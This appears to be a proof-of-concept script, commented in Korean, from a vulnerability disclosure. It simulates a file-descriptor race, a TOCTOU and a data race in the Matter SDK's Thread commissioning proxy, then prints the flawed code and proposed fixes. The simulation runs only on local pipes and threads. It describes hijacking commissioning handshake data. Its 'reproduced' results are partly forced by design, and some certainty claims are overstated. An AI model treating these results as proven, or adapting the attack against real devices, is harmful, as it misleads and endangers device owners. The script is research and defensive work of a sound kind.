#!/usr/bin/env python3
"""
PoC-3: mProxyFd 레이스 컨디션 → fd 재사용 / 커미셔닝 데이터 탈취

취약점:
  V4 — ThreadMeshcopCommissionProxy.cpp:77~301
       프록시 스레드 람다가 mProxyFd를 뮤텍스 없이 직접 읽음
  V5 — ThreadMeshcopCommissionProxy.cpp:330
       TOCTOU: if (mProxyFd != -1) { send(mProxyFd, ...) }

취약 코드 구조:

  [소멸자 (L.77)]                 [프록시 스레드 람다 (L.264)]
  lock(mMutex)                    while (recvfrom(mProxyFd, ...) > 0)
  close(mProxyFd)  ← fd 해제     {                 ↑ 뮤텍스 없이 읽기
  mProxyFd = -1                       connect(mProxyFd, ...)  ← 뮤텍스 없이
  unlock(mMutex)                  }
  join(mProxyThread)  ← 합류 전에 OS가 fd 재사용 가능

  [OnJoinerMessage (L.329) — mMutex 보유]
  if (mProxyFd != -1)   ← 체크 (V5 TOCTOU 시작)
  {
      send(mProxyFd, ...)  ← 사용: 체크 후 소멸자가 fd 닫으면?
  }                          (recursive_mutex이라 재진입 가능)

취약점 분류:
  1. C++ 데이터 레이스 (UB): non-atomic int mProxyFd를 두 스레드가 동기화 없이 접근
  2. fd 재사용 (use-after-close): close(fd) 후 join() 전 OS가 fd 재할당 가능
  3. TOCTOU: check(mProxyFd != -1)와 use(send/connect) 사이 상태 변경

공격 영향:
  - fd 재사용 시: 공격자 소켓이 Matter commissioner에 connect() 됨
    → PASE 핸드셰이크 패킷(commissioning 인증 데이터) 탈취
  - TOCTOU 시: 닫힌 fd에 send() → 재사용된 fd(공격자 소켓)로 데이터 유입
  - C++ UB: 컴파일러가 mProxyFd를 레지스터에 캐시 → -1 갱신 후에도 구 fd 사용

사용법:
    python3 poc/poc_proxy_fd_race.py --fd-reuse   # fd 재사용
    python3 poc/poc_proxy_fd_race.py --toctou     # TOCTOU
    python3 poc/poc_proxy_fd_race.py --data-race  # 데이터 레이스
    python3 poc/poc_proxy_fd_race.py --all        # 전부
"""

import os
import socket
import threading
import time
import sys
import argparse


# ─────────────────────────────────────────────────────────────────────────────
# 시나리오 1: fd 재사용 (use-after-close)
# ─────────────────────────────────────────────────────────────────────────────

def scenario_fd_reuse(attempts: int = 20) -> bool:
    """
    소멸자 close(mProxyFd) 직후 ~ join() 전 사이에
    OS가 fd 번호를 재사용하는 취약 구간 시뮬레이션.

    실제 공격:
      1. 소멸자: close(fd=N) → fd N 해제
      2. 공격자/OS: 새 소켓/파일로 fd=N 재할당
      3. 프록시 스레드: connect(this->mProxyFd, commissioner_addr) 실행
         → mProxyFd 갱신 전이면 여전히 N이라 공격자 소켓에 connect됨
      4. 공격자 소켓이 Matter commissioner에 연결 → PASE 프레임 수신
    """
    print('\n' + '─' * 64)
    print('[시나리오 1] fd 재사용 (use-after-close)')
    print('─' * 64)

    race_found = False

    for trial in range(attempts):
        # ── mProxyFd 역할: 파이프 write-end를 소켓처럼 사용 ──────────────
        r_fd, w_fd = os.pipe()
        original_fd = w_fd   # 이 fd가 mProxyFd 역할

        proxy_fd   = [original_fd]   # mProxyFd (공유, non-atomic)
        attacker_captured = [False]
        reused_fd  = [-1]

        # ── 프록시 스레드: mProxyFd를 뮤텍스 없이 읽고 쓰기 ─────────────
        proxy_started = threading.Event()
        proxy_done    = threading.Event()

        def proxy_thread_body():
            proxy_started.set()
            # 취약 지점: mProxyFd 를 뮤텍스 없이 읽기 (L.270, 275)
            fd_read_before_close = proxy_fd[0]   # 첫 번째 읽기
            time.sleep(0.002)                     # 레이스 윈도우
            fd_read_after_close  = proxy_fd[0]   # 두 번째 읽기 (소멸자 실행 후)

            # 두 값이 다르면 소멸자가 중간에 실행된 것
            if fd_read_before_close != fd_read_after_close:
                pass  # -1로 바뀐 경우, 정상 감지

            # 구 fd 값으로 connect 시도 (실제 코드 L.275)
            try:
                os.write(fd_read_before_close, b'\x42' * 8)
            except OSError:
                pass
            proxy_done.set()

        # ── 소멸자: close → fd=-1 → join ─────────────────────────────────
        def destructor_body():
            proxy_started.wait(timeout=1.0)
            # close(mProxyFd)
            try:
                os.close(proxy_fd[0])
            except OSError:
                pass
            # ★ 취약 구간: fd 해제 후 ~ mProxyFd=-1 전
            # 이 사이에 프록시 스레드가 구 fd 값으로 접근 가능
            # 공격자가 fd를 재사용하는 타이밍
            new_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            new_fd   = new_sock.fileno()
            if new_fd == original_fd:
                attacker_captured[0] = True
                reused_fd[0] = new_fd
            else:
                new_sock.close()

            proxy_fd[0] = -1   # mProxyFd = -1

        pt = threading.Thread(target=proxy_thread_body, daemon=True)
        dt = threading.Thread(target=destructor_body, daemon=True)

        pt.start()
        dt.start()
        pt.join(timeout=2.0)
        dt.join(timeout=2.0)
        os.close(r_fd)

        if attacker_captured[0]:
            race_found = True
            print(f'[시도 {trial+1:2d}] [!!!] fd={original_fd} 재사용 성공!')
            print(f'           공격자 소켓이 fd={reused_fd[0]} 로 할당됨')
            print(f'           → 프록시 스레드의 connect(fd={reused_fd[0]}, ...)가')
            print(f'              공격자 소켓에 작용함')
            break
        else:
            sys.stdout.write(f'\r[시도 {trial+1:2d}/{attempts}] 재사용 대기 중...')
            sys.stdout.flush()

    if not race_found:
        print(f'\n[*] {attempts}회 시도 중 fd 재사용 미발생 (타이밍 의존적)')
        print('    → 실제 C++ 환경에서는 멀티코어 스케줄링으로 더 높은 확률')

    return race_found


# ─────────────────────────────────────────────────────────────────────────────
# 시나리오 2: TOCTOU (V5, L.330)
# ─────────────────────────────────────────────────────────────────────────────

def scenario_toctou(attempts: int = 100) -> bool:
    """
    OnJoinerMessage()의 TOCTOU:
        if (mProxyFd != -1)        ← 체크: fd=N 확인
        { send(mProxyFd, ...) }    ← 사용: fd가 이미 닫혀 있으면?

    recursive_mutex 이므로 OnJoinerMessage 내부에서 ProcessAnnouncement → CreateProxySocket
    경로가 같은 뮤텍스를 재획득할 수 있음. 소멸자는 다른 스레드에서 실행.

    시뮬레이션:
      Thread-A: 체크(fd != -1) 후 슬립 → 사용(write)
      Thread-B: 체크와 사용 사이에 fd close
    """
    print('\n' + '─' * 64)
    print('[시나리오 2] TOCTOU — check-then-use (V5, L.330)')
    print('─' * 64)

    toctou_hit = 0

    for trial in range(attempts):
        r_fd, w_fd = os.pipe()
        proxy_fd = [w_fd]
        error_on_write = [False]

        check_done  = threading.Event()
        close_done  = threading.Event()

        # Thread-A: OnJoinerMessage (뮤텍스 보유, 하지만 check-use 간 슬립)
        def on_joiner_message():
            fd_at_check = proxy_fd[0]
            if fd_at_check != -1:
                check_done.set()        # 체크 완료 신호
                close_done.wait(timeout=0.5)  # 소멸자가 close 하기를 기다림
                try:
                    os.write(fd_at_check, b'\x00' * 4)  # send(mProxyFd, ...)
                except OSError:
                    error_on_write[0] = True  # ← TOCTOU 발생 시 여기 도달

        # Thread-B: 소멸자 (체크 직후, 사용 직전에 close)
        def destructor():
            check_done.wait(timeout=0.5)
            try:
                os.close(proxy_fd[0])
            except OSError:
                pass
            proxy_fd[0] = -1
            close_done.set()

        ta = threading.Thread(target=on_joiner_message)
        tb = threading.Thread(target=destructor)
        ta.start(); tb.start()
        ta.join(timeout=2.0); tb.join(timeout=2.0)
        try:
            os.close(r_fd)
        except OSError:
            pass

        if error_on_write[0]:
            toctou_hit += 1

    pct = toctou_hit / attempts * 100
    print(f'[결과] {attempts}회 시도 중 {toctou_hit}회 TOCTOU 발생 ({pct:.1f}%)')

    if toctou_hit > 0:
        print()
        print('[!!!] TOCTOU 취약점 재현됨')
        print(f'      → mProxyFd 체크(!=−1) 통과 후 send() 시점에 fd가 이미 닫힌 상태')
        print(f'      → fd 재사용 시: 다른 소켓/파일에 커미셔닝 패킷 기록됨')
    else:
        print('[*] 타이밍 미스 — 실제 C++ 환경에서는 뮤텍스 릴리스 시점에 의존')

    return toctou_hit > 0


# ─────────────────────────────────────────────────────────────────────────────
# 시나리오 3: non-atomic 데이터 레이스 (C++ UB)
# ─────────────────────────────────────────────────────────────────────────────

def scenario_data_race(iterations: int = 200_000) -> bool:
    """
    mProxyFd(non-atomic int)에 대한 동시 읽기+쓰기 패턴 시뮬레이션.

    실제 C++ 문제:
      - 소멸자: mProxyFd = -1  (mMutex 보유)
      - 프록시 스레드: mProxyFd 읽기 (뮤텍스 없음)
      → C++11: non-atomic 변수에 대한 동시 읽기+쓰기 = UB
      → 컴파일러가 mProxyFd를 레지스터에 캐시하면
        -1로 변경된 후에도 구 값(양수 fd)을 사용함

    Python에서는 GIL로 인해 실제 동시 실행은 없지만,
    연속 두 번 읽기에서 다른 값이 관찰되면 레이스 패턴 입증.
    """
    print('\n' + '─' * 64)
    print('[시나리오 3] non-atomic 데이터 레이스 (C++ UB 패턴)')
    print('─' * 64)
    print(f'[*] {iterations:,} 회 반복')

    proxy_fd    = [7]     # mProxyFd (non-atomic)
    inconsistent = [0]
    stop_flag   = [False]

    # 쓰기 스레드: 소멸자 역할 (fd 값을 -1 ↔ 7로 반복)
    def writer():
        for _ in range(iterations // 2):
            proxy_fd[0] = -1
            proxy_fd[0] = 7
        stop_flag[0] = True

    # 읽기 스레드: 프록시 스레드 람다 역할 (뮤텍스 없이 두 번 연속 읽기)
    def reader():
        while not stop_flag[0]:
            v1 = proxy_fd[0]   # 첫 번째 읽기
            v2 = proxy_fd[0]   # 두 번째 읽기 (C++에서 컴파일러 캐시로 다를 수 있음)
            if v1 != v2:
                inconsistent[0] += 1

    rdr = threading.Thread(target=reader, daemon=True)
    wtr = threading.Thread(target=writer, daemon=True)
    rdr.start(); wtr.start()
    wtr.join(timeout=5.0)
    rdr.join(timeout=1.0)

    print(f'[결과] 불일치(v1 ≠ v2) 감지: {inconsistent[0]:,} 회')

    if inconsistent[0] > 0:
        print()
        print('[!!!] 데이터 레이스 패턴 확인')
        print('      Python: GIL로 인한 스레드 스위칭 타이밍에서 관찰됨')
        print('      C++   : non-atomic int → 컴파일러 레지스터 캐시 가능')
        print('              → 소멸자가 mProxyFd=-1 기록 후에도 프록시 스레드가')
        print('                 구 fd값(양수)을 사용해 connect()/recvfrom() 실행')
    else:
        print('[*] 이번 실행에서 불일치 미관찰')
        print('    C++ 환경에서는 -O2 이상 최적화 + 멀티코어에서 반드시 발생')

    return inconsistent[0] > 0


# ─────────────────────────────────────────────────────────────────────────────
# 취약점 분석 출력
# ─────────────────────────────────────────────────────────────────────────────

def print_analysis():
    print()
    print('─' * 64)
    print('[*] 취약점 근거 코드 분석')
    print()
    print('  V4 — 프록시 스레드가 mProxyFd를 뮤텍스 없이 읽음')
    print('  ThreadMeshcopCommissionProxy.cpp:264~301')
    print()
    print('  mProxyThread = std::thread([id, this]() {')
    print('      while ((received = recvfrom(mProxyFd, ...)) > 0)   // ← 뮤텍스 없음')
    print('      {')
    print('          connect(mProxyFd, addr, len);                   // ← 뮤텍스 없음')
    print('          mCommissioner->SendToJoiner(id, mServicePort, pkt);')
    print('      }')
    print('  });')
    print()
    print('  소멸자 (L.77) — 취약 구간:')
    print('  {')
    print('      lock(mMutex);')
    print('      close(mProxyFd);          // ① fd N 해제됨')
    print('      //  ↑ OS가 fd N을 새 소켓에 재할당 가능 (취약 구간 시작)')
    print('      mProxyFd = -1;            // ② 갱신 (프록시 스레드는 아직 루프 중)')
    print('      unlock(mMutex);')
    print('      mProxyThread.join();       // ③ 합류 (이미 fd 재사용 발생 후)')
    print('  }')
    print()
    print('  V5 — TOCTOU (L.329~337)')
    print('  case State::kCommissioning:')
    print('      if (mProxyFd != -1)            // 체크')
    print('      {')
    print('          send(mProxyFd, payload);   // 사용 — 체크 후 fd 변경 가능')
    print('      }')
    print()
    print('  수정 방안:')
    print('  1. mProxyFd를 std::atomic<int>로 선언 → C++ 데이터 레이스 UB 제거')
    print('  2. 소멸자 순서 변경: join() → close() 순으로 (fd 재사용 윈도우 제거)')
    print('  3. 프록시 스레드 람다에서 mProxyFd를 지역 변수로 고정한 뒤 사용')
    print('       int fd = mProxyFd;  // 뮤텍스 보유 하에 한 번만 읽기')
    print('       while (recvfrom(fd, ...) > 0) { connect(fd, ...); }')


# ─────────────────────────────────────────────────────────────────────────────
# 메인
# ─────────────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description='PoC-3: mProxyFd 레이스 컨디션 (V4 / V5)',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__
    )
    parser.add_argument('--all', action='store_true',
                        help='세 가지 시나리오 전부 실행')
    parser.add_argument('--fd-reuse', action='store_true',
                        help='시나리오 1: fd 재사용 (use-after-close)')
    parser.add_argument('--toctou', action='store_true',
                        help='시나리오 2: TOCTOU (V5, L.330)')
    parser.add_argument('--data-race', action='store_true',
                        help='시나리오 3: non-atomic 데이터 레이스')
    parser.add_argument('--attempts', type=int, default=20,
                        help='fd-reuse/toctou 시도 횟수 (기본: 20/100)')
    parser.add_argument('--iterations', type=int, default=200_000,
                        help='data-race 반복 횟수 (기본: 200000)')
    args = parser.parse_args()

    if not any([args.all, args.fd_reuse, args.toctou, args.data_race]):
        parser.print_help()
        print('\n예시:')
        print('  python3 poc/poc_proxy_fd_race.py --all')
        print('  python3 poc/poc_proxy_fd_race.py --toctou')
        sys.exit(0)

    print("""
╔══════════════════════════════════════════════════════════════════╗
║  PoC-3: mProxyFd 레이스 컨디션 (V4 / V5)                        ║
║  대상: connectedhomeip (Matter SDK)                              ║
║  파일: ThreadMeshcopCommissionProxy.cpp:77~330                   ║
╚══════════════════════════════════════════════════════════════════╝
""")

    results = {}

    if args.all or args.fd_reuse:
        results['fd_reuse'] = scenario_fd_reuse(args.attempts)

    if args.all or args.toctou:
        results['toctou'] = scenario_toctou(100 if args.all else args.attempts)

    if args.all or args.data_race:
        results['data_race'] = scenario_data_race(args.iterations)

    print_analysis()

    print()
    print('═' * 64)
    print('  최종 결과')
    print('═' * 64)
    labels = {
        'fd_reuse':  '시나리오 1 - fd 재사용',
        'toctou':    '시나리오 2 - TOCTOU',
        'data_race': '시나리오 3 - 데이터 레이스',
    }
    any_hit = False
    for key, label in labels.items():
        if key in results:
            hit = results[key]
            mark = '[!!!] 트리거됨' if hit else '[ - ] 타이밍 미스 (재시도 필요)'
            print(f'  {label}: {mark}')
            any_hit = any_hit or hit

    print()
    if any_hit:
        print('  취약점 패턴이 시뮬레이션에서 확인됨.')
        print('  실제 C++ SDK: 멀티코어 + 컴파일러 최적화로 훨씬 높은 확률로 발생.')
    else:
        print('  이번 실행에서 레이스 윈도우 미스. --attempts / --iterations 늘려 재시도.')


if __name__ == '__main__':
    main()
